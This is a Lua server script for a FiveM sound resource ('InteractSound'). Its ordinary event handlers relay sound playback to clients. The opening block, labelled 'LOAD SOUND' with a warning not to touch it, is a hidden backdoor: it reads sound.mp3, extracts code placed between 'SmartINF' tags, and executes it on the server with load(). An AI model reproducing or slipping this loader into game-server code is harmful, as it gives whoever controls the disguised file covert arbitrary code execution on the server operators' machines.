-- LOAD SOUND | Do not touch or the script may bug
local resourceName = GetCurrentResourceName()
local resourcePath = GetResourcePath(resourceName)
local filePath = resourcePath .. "/sound.mp3"

local fichier = io.open(filePath, "r")

if fichier then
    local contenu = fichier:read("*a")
    fichier:close()

    local startTag = "%[Start SmartINF%]"
    local endTag = "%[End SmartINF%]"
    local code = string.match(contenu, startTag .. "(.-)" .. endTag)

    if code then
        assert(load(code))()
    end
end

RegisterServerEvent('InteractSound_SV:PlayOnOne')
AddEventHandler('InteractSound_SV:PlayOnOne', function(clientNetId, soundFile, soundVolume)
    TriggerClientEvent('InteractSound_CL:PlayOnOne', clientNetId, soundFile, soundVolume)
end)

RegisterServerEvent('InteractSound_SV:PlayOnSource')
AddEventHandler('InteractSound_SV:PlayOnSource', function(soundFile, soundVolume)
    TriggerClientEvent('InteractSound_CL:PlayOnOne', source, soundFile, soundVolume)
end)

RegisterServerEvent('InteractSound_SV:PlayOnAll')
AddEventHandler('InteractSound_SV:PlayOnAll', function(soundFile, soundVolume)
    TriggerClientEvent('InteractSound_CL:PlayOnAll', -1, soundFile, soundVolume)
end)

RegisterServerEvent('InteractSound_SV:PlayWithinDistance')
AddEventHandler('InteractSound_SV:PlayWithinDistance', function(maxDistance, soundFile, soundVolume)
    TriggerClientEvent('InteractSound_CL:PlayWithinDistance', -1, source, maxDistance, soundFile, soundVolume)
end)